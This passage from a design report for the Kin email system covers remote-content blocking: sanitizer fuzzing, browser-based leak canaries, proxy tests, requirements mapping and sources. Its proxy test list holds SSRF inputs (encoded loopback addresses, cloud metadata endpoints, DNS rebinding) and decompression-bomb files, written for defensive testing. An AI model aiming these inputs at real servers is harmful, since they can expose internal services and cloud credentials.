- Invariants checked on every output, including fuzzed inputs: the tag set equals the builder table
  (a test enumerates both); no attribute variant can hold a URL (compile-time); serialized CSS
  contains `url(` only as `url("blob:` placeholders; every ref has a `kind` and a node; bounds hold;
  the export path satisfies `parse(serialize(t)) == t`.
- `cargo-fuzz` over html5lib-tests tree-construction inputs, the corpus, and generated HTML and CSS;
  any panic, any invariant failure, any output growth above 4x input is a bug.
- Differential: ammonia 4.2.5 with an `attribute_filter` that records every URL it sees, plus a
  CSS `url` scanner, must find no URL that `kin-sanitizer` did not record (the reverse direction is
  expected: Kin records `srcset`, `background`, nested CSS functions).

### 8.3 Browser as oracle for completeness

For each message of set E: load the **raw** HTML in headless Chromium with no sandbox and no CSP,
intercept every request with the DevTools `Fetch` domain (answer 1x1), scroll to the end, hover and
focus every element, emulate print media; collect the requested URLs; assert that every one appears
in `kin-sanitizer`'s `refs` for that message. Whatever a browser would load, Kin must know about:
this finds the next "body background" or "feImage" automatically instead of after a CVE.

### 8.4 End-to-end canary in a real browser

The harness of section 1, run against the real Kin client (engine worker, typed tree, frame):

1. Per vector a unique hostname and a TCP listener; record HTTP requests and bare connections.
2. DNS level: Chromium NetLog with real resolution of `.test` names (the method of 1.1); Firefox
   with `MOZ_LOG=nsHostResolver:5` [R]; WebKit through a local resolver if available.
3. Engines: Playwright Chromium, Firefox and WebKit on Linux in CI; a periodic Safari job on a macOS
   runner with `safaridriver` enabled on that machine [A].
4. Interaction: hover, focus and click every element, emulate print, scroll; a 5 s hold for timers;
   frames on screen (the throttling artifact of 1.2 point 6).
5. Pass criterion: zero events of any kind for every vector before approval; after "Load once",
   exactly one upstream request per non-tracker ref at a test upstream behind the proxy, none for
   tracker refs, and none from the browser to any host.
6. Engine canaries: the raw configurations C3, C4 and C6 are run with the expected leak sets of 1.2
   recorded; a change (a new leak, or Chrome starting to enforce CSP on `prerender`) raises an alert.
7. Release gate: any failure blocks a release.

The published Docker image (R11) ships `kin selftest privacy`, which runs sets A and B against the
running instance with a headless browser sidecar, so a self-hoster can see the guarantee hold on
their own deployment [A].

### 8.5 Proxy tests

- SSRF: IPv4 literals in decimal, octal and hex (`2130706433`, `0177.0.0.1`, `0x7f.1`); IPv6
  `[::ffff:127.0.0.1]`, `[::ffff:7f00:1]`, `[64:ff9b::7f00:1]`, `[2002:7f00:1::]`, `[fe80::1%25eth0]`;
  `0.0.0.0`; `169.254.169.254`; `168.63.129.16`; `fd00:ec2::254`; names answering mixed public and
  private sets; a rebinding resolver alternating answers with TTL 0; redirects to private space;
  `https` to `http` downgrade; userinfo; non-standard ports; IDN hosts.
- Resources: 1 GB body, slow drip, gzip and PNG zlib bombs, 50,000 x 50,000 dimensions, animated
  GIF with 10,000 frames, GIF/HTML polyglot, SVG, a `Content-Type` that lies.
- Headers: the exact upstream request is asserted byte for byte; `Set-Cookie` and `ETag` from
  upstream never influence a later request; no conditional requests.
- Trust: spoofed From (`dmarc=fail`) with an "always" rule renders blocked with the banner; list
  mail with only ARC gets no "always" offer; DKIM-aligned mail without a DMARC record gets it.

---

## 9. Requirements this topic touches

| Req | Effect of this design |
|---|---|
| R2 custom domains | The mail frame needs no DNS name of its own: its document is served from the shell's origin and the sandbox gives it an opaque origin. The user-content name that `$R/cloud.md` already publishes (`u.<domain>`) stays for file views and third-party frames; a separate registrable domain is the hardened option (4.3) |
| R3 JMAP | Two vendor capabilities (`remote-content`, `sender-trust`); without them in `using` the server behaves as plain RFC 8621. Third-party clients get raw HTML and their own blocking, as `$R/jmap.md` §9.1 notes |
| R5, R6 files, PDFs, calendar, contacts, notes | One rule for every app: any HTML, SVG, PDF, iCalendar or vCard content goes through `kin-sanitizer` or the no-network PDF frame; URIs inside calendar and contact data are links, never fetches (X8, X9, X12) |
| R7 Rust/WASM | `kin-sanitizer` is Rust for server and client (its dependencies build for `wasm32-unknown-unknown`, 1.6); the frame bootstrap is one of the JavaScript islands `$R/client.md` already lists |
| R8 storage | Approved images are content-addressed blobs in the bucket next to the message, sealed in sealed accounts; render trees are cached client-side; `SenderRule` is the only new table |
| R9 Kith | Cedar actions `Tenant.manageRemoteContent`, `SenderRule.set`, `RemoteContent.fetch`; per-user decisions in shared mailboxes |
| R10, R15 extensibility and manifests | A plugin that renders message content receives the render tree and runs under the same constant frame policy; a plugin manifest cannot ask for both network access and message bodies [A]. The app's own web manifest references only Kin-origin icons; the mail frame sets `manifest-src 'none'` |
| R11 Docker image | Proxy in-process; the demo's sample messages "with tracking pixels" (`$R/product.md` demo mode) point at a bundled local canary whose counter shows zero; `kin selftest privacy` (8.4) |
| R12 cloud, Terraform | The cluster module puts `kin rcproxy` in an egress-only subnet with no route to databases, the bus or metadata endpoints (4.6) |
| R14 E2EE, sealed by default | Ingest sanitizes in RAM and seals the report (consistent with E2EE ingest step 7, "nothing is fetched"); the client re-sanitizes; the proxy seals fetched bytes to the account's epoch inbound key; delivery-time prefetch in sealed accounts needs an opt-in server-readable rule (7.2). EFAIL rules: never load remote content for a message whose encrypted parts lack integrity protection (Thunderbird's rule, `nsMsgContentPolicy.cpp:350-361` [V]); render each decrypted part in its own tree root with no outer CSS (Thunderbird CVE-2026-0818); an approval covers decrypted parts only when the whole message was encrypted with integrity [A] |
| R16 offline | Sanitizing (the sanitizer WASM is precached, `$R/offline.md`), rendering (the frame document is constant and precached; the `srcdoc` fallback needs no fetch at all), approved images and decisions all work offline; a "Load once" while offline queues the fetch and says so |
| R17 version history | Trees and caches carry sanitizer and list versions and are rebuilt on upgrade, so a sanitizer fix reaches old mail without a server migration; tracker-list releases are content-addressed; rule changes are JMAP state changes |
| R18, R20 realtime | Rule and list changes are ordinary StateChange events over the bus, SSE or WebSocket; no message content or URL ever travels on the bus |
| R19 GraphQL | Same types, same nulls for sealed accounts |
| R20, R21 serverless and hosting modes | The proxy runs in-process, as its own service, or as a function; the SSRF guard is the same code in all three, and the function placement must also keep the Lambda runtime API on loopback unreachable (4.6) |

---

## 10. Consistency with the sibling reports

| Report | Point | Position here |
|---|---|---|
| `$R/client.md` decision 8, §1.9, §5.3 | Sanitize in Rust in the worker; opaque-origin iframe (`sandbox="allow-scripts"`) with its own CSP header, fed over `postMessage`; measured independently that CSP does not stop meta refresh (with scripts), prerender, preconnect or the iframe connection, and concluded "The frame document's CSP is therefore a backstop for subresource fetches, not the guarantee" | **Agree** on all of it; the two harnesses found the same leak set. Additions: the CSP `sandbox` directive in the header; `style-src 'none'` with CSSOM styling (1.5) instead of `'unsafe-inline'`; serve from the app origin unless the user-content host is a separate registrable domain |
| `$R/client.md` §5.2 | `SanitizedBody.html: String` with `data-kin-r` placeholders, then `DOMParser` in the frame and a JavaScript second-line filter (a list of removed elements and attributes) before adoption | **Disagree**: send the typed tree as an opcode stream and build from a fixed table (4.4). The second-line filter is a denylist (a future request-making element passes it), the frame re-parses sender markup with a second parser, and style attributes then need `'unsafe-inline'`. If `DOMParser` stays, its filter must be an allowlist of the 4.4 table, and C7's leak set is its test |
| `$R/client.md` decision 9 | "The frame never touches the network"; after approval the engine fetches through the proxy (by index for hosted accounts, with e2ee.md D23 tickets for sealed ones) and transfers the bytes; the frame makes the blob URLs | **Agree**; identical to 4.2 and 4.6 |
| `$R/client.md` §4 | `cid:` images transferred as buffers and turned into `blob:` URLs inside the frame | **Agree**; measured (1.5) |
| `$R/jmap.md` §9.1, §9.2 | `remote-content` and `sender-trust` capabilities, `remoteContent`, `remoteContentPolicy`, `SenderRule`, proxy | **Adopt**, with refinements (7.3): computed client-side in sealed accounts, a `RemoteContent/fetch` method, `authenticatedFrom`, `prefetch`/`serverReadable`/`requireAuth`/`source` on rules, `allow` refused on rules |
| `$R/product.md` "Remote content" 1-5 | Nothing loads by default; per message, sender, domain; served from Kin's origin; trackers stay blocked; org default lockable | **Agree** |
| `$R/product.md` "Remote content" 6 | "The server never pre-fetches at delivery" | **Disagree for "always" senders** (D7): the user has already approved them, and fetching at arrival is the only way the open stays private. For everyone else, agree: nothing before approval |
| `$R/product.md` acceptance | Corpus of 1,000 messages, zero requests to hosts other than Kin's | **Agree, stricter**: zero to any host including Kin's before approval, plus DNS level (8.4) |
| `$R/inspiration.md` D4 | Fetch nothing until approval; proxy with a published identity; name trackers; refuse SVG; cap size; optional fetch at delivery for approved senders | **Agree** on every point |
| `$R/mail.md` T16, D6-D10 | No server component follows URLs in mail; Authentication-Results with Kin's authserv-id; ARC never trusted by default | **Agree**; authOK is built on them |
| `$R/e2ee.md` §6.1 step 7, D23, §13 R4 row | Ingest lists remote resources and tracker verdicts in RAM, nothing is fetched; ingest-minted HMAC proxy tickets; the proxy fetches only ticketed URLs on approval; per-account caches | **Adopt** (4.6, 7.3); this report adds the opt-in server-readable rule for delivery-time prefetch in sealed accounts and the `doc.remote` schema that carries the tickets |
| `$R/storage.md` `doc` record | `? "remote": { * tstr => any }`, "schema in tracking.md" | Schema given in 7.3 |
| `$R/cloud.md` `usercontent_hostname`, `$R/offline.md` origin layout | A user-content origin (`u.<domain>` by default) for "sandboxed message and file views" and third-party app frames | **Partly disagree for mail**: no sender bytes are ever served to the mail frame (it gets a typed tree), and a subdomain adds no process isolation, so the constant frame document is better served from the shell origin where the service worker can precache it; use the user-content host for the mail frame only when it is a separate registrable domain. Keep it for file views and third-party frames, where real documents are served |
| `$R/ecosystem.md` §4.29, §4.22 | `ammonia` 4.2.5 as the HTML sanitizer on server and client; `lol_html` to rewrite image URLs for proxying; `resvg` never for SVG from mail | **Disagree** on the first two (D4): ammonia's output is a string the browser would re-parse, and its two remote-content gaps were measured (1.4); URL rewriting with `lol_html` keeps URLs in the markup, which the URL-free tree avoids altogether. Keep both crates as test oracles. **Agree** on `resvg`, and on the MPL-2.0 `cssparser` allowed by name |
| `$R/cryptpad.md` §6.1 | Two-origin sandbox | Considered (4.3); the hardened option, not the default |
| `$R/conventions.md` | Normative text in `spec/` with vectors | Corpus goes to `spec/vectors/remote-content/` |

---

## 11. Open questions and assumptions

Questions only the owner can answer:

1. **Prefetch at delivery for "always" senders**: on by default (recommended, D7) or off as
   `$R/product.md` proposes?
2. Offer "protect my other mail apps" in hosted accounts, rewriting remote URLs in the IMAP copy
   (breaks DKIM and S/MIME on that copy, 4.5)?
3. Keep an explicit "load everything, trackers included" choice, or never offer it?
4. Which domain hosts the vendor capability URLs and the proxy's identity page (needed for the
   `User-Agent` string)?
5. May an organisation force-allow remote content over a user's "never" (internal newsletters)?
6. Show BIMI logos (a per-domain fetch by the server at delivery, displayed only as an image)?
7. Report the ammonia nested-function URL-filter gap (1.4) upstream? Nothing was sent from here.
8. For the hosted service, pay for a separate registrable domain so message rendering gets process
   isolation (the hardened variant of 4.3), or serve the frame document from the shell origin as for
   self-hosting (recommended default)?

Assumptions made in this report: the names `kin-sanitizer`, `kin-rcproxy`, `RemoteContent/fetch`
and the Rust shapes in 4.4; the bounds and limits in 4.6 and 5.3; that the owner's "JavaScript
islands are fine" covers a 2 KB frame bootstrap; that Safari behaves per WebKit bug 218086 (not
measured here); that CI will have Playwright's three engines and a macOS runner; the legal reading
that unmodified MPL-2.0 dependencies (`cssparser`) are compatible with Apache-2.0 distribution.

---

## 12. Sources

Measurements (all under `$T`): `scripts/corpus.py`, `canary.py`, `expected.py`, `builder_test.py`,
`netlog_run.py`, `netlog_dns_run.py`, `netlog_parse.py`, `scripted_frame.py`, `cssom_test.py`,
`gen_report_tables.py`;
`results/canary-run1.json` (121 vectors, early harness), `canary-run2.json`, `canary-run3-tiny.json`,
`canary-run4-netlog.json`, `canary-run5-dns.json`, `canary-run6-scripted.json`,
`canary-run7-scripted-dns.json`, `canary-run8-dns-control.json`, `ammonia-default.json`,
`ammonia-noremote.json`, `ammonia-mailstyle.json`, `netlog-*summary.json`, `summary_v2.json`,
`catalogue_v2.md`; `ammonia_probe/`; `wasmcheck/` (`results.txt`, `results2.txt`).

Specifications [V, local copies]: CSP Level 3 Editor's Draft of 11 November 2026
(`$T/fetch/specs/csp3-ed.txt`, https://w3c.github.io/webappsec-csp/); HTML Living Standard of 22
November 2026, iframe, links, semantics and browsers sections (`$T/fetch/specs/html-*.txt`,
https://html.spec.whatwg.org/); RFC 8621 §9.2, RFC 2557 §5 and §8.2, RFC 2392, RFC 2046, RFC 8098,
RFC 9989 (`$T/fetch/rfc/`, https://www.rfc-editor.org/rfc/); IANA IPv4 and IPv6 Special-Purpose
Address Registries (`$T/fetch/proxy/v4.csv`, `v6.csv`); MDN pages for `iframe`,
`X-DNS-Prefetch-Control`, `prefetch-src`, `rel=dns-prefetch` (`$T/fetch/mdn/`).

Vendors [V fetched today unless marked]:
https://knowledge.workspace.google.com/admin/gmail/advanced/set-up-an-image-url-proxy-allowlist ;
https://words.filippo.io/how-the-new-gmail-image-proxy-works-and-what-this-means-for-you/ ;
https://www.apple.com/legal/privacy/data/en/mail-privacy-protection/ ;
https://fastmail.com/blog/better-security-and-privacy-through-image-proxying ;
https://proton.me/support/email-tracker-protection ; https://hey.com/spy-trackers/ ;
https://signalvnoise.com/svn3/spy-pixels-are-evolving-like-malware-so-heys-adapting/ ;
https://tuta.com/blog/content-security-policy ;
https://mailbox.org/en/news/new-setting-downloading-externally-hosted-images-emails/ ;
https://duckduckgo.com/duckduckgo-help-pages/email-protection/what-is-duckduckgo-email-protection ;
https://spreadprivacy.com/introducing-email-protection-beta/ ;
https://support.microsoft.com/en-us/outlook/external-image-protection-in-outlook-com ;
https://docs.aws.amazon.com/ses/latest/dg/configure-custom-open-click-domains.html ;
https://bugs.webkit.org/show_bug.cgi?id=218086 ; https://easylist.to/pages/licence.html ;
[R, search results only] Mailgun domain tracking API docs, Twilio SendGrid tracking and link-branding
docs, Microsoft classic Outlook picture-blocking pages, PixelBlock and Ugly Email store listings.

Source code [V]: ammonia 4.2.5 (`$T/fetch/ammonia/src_lib.rs`, CHANGELOG, Cargo.toml; `style.rs` in
`$T/cargo-home/registry/src/*/ammonia-4.2.5/src/`); Thunderbird `mailnews/base/src/nsMsgContentPolicy.cpp`
(comm-central, copy `$T/fetch/tb/`); MailTrackerBlocker `MTBBlockedMessage.m`; Simplify
`simplify-tracker-blocklist.js`; Trocker `lists.js`.

Advisories [V]: RustSec pages for ammonia and the parser crates (`$T/fetch/rustsec/`,
https://rustsec.org/packages/ammonia.html); NVD CVE JSON for every CVE cited (`$T/fetch/nvd/`,
https://services.nvd.nist.gov/rest/json/cves/2.0); EFAIL, USENIX Security 2018 (`$T/fetch/efail/`).

Lists and licences [V, raw GitHub files in `$T/fetch/lists/` and `$T/fetch/lic/`]:
easylist/easylist, uBlockOrigin/uAssets, AdguardTeam/AdguardFilters, duckduckgo/tracker-radar,
duckduckgo/tracker-blocklists, duckduckgo/privacy-configuration, disconnectme/disconnect-tracking-protection,
apparition47/MailTrackerBlocker, leggett/simplify-trackers, trockerapp/trocker,
OneClickLab/ugly-email-trackers, OneClickLab/ugly-email-extension, ClearURLs/Rules,
brave/adblock-lists; commit feeds `https://github.com/<owner>/<repo>/commits.atom` (`$T/fetch/atom/`).

Crates [V]: `https://crates.io/api/v1/crates/<name>` responses in `$T/fetch/crates/` and dependency
lists in `$T/fetch/deps/`; crate READMEs in `$T/fetch/readme/`; go-camo README and licence in
`$T/fetch/proxy/`.

Sibling reports [V read today]: `$R/client.md`, `$R/jmap.md`, `$R/product.md`, `$R/inspiration.md`,
`$R/mail.md`, `$R/cryptpad.md`, `$R/conventions.md`, `$R/kith.md`, `$R/e2ee.md` (and its drafts in
`$R/scratch-e2ee/`), `$R/storage.md`, `$R/ecosystem.md`, `$R/cloud.md`, `$R/offline.md`; `$R/api.md`,
`$R/realtime.md`, `$R/versioning.md`, `$R/dns.md` were checked for overlaps and have none that change
this design.
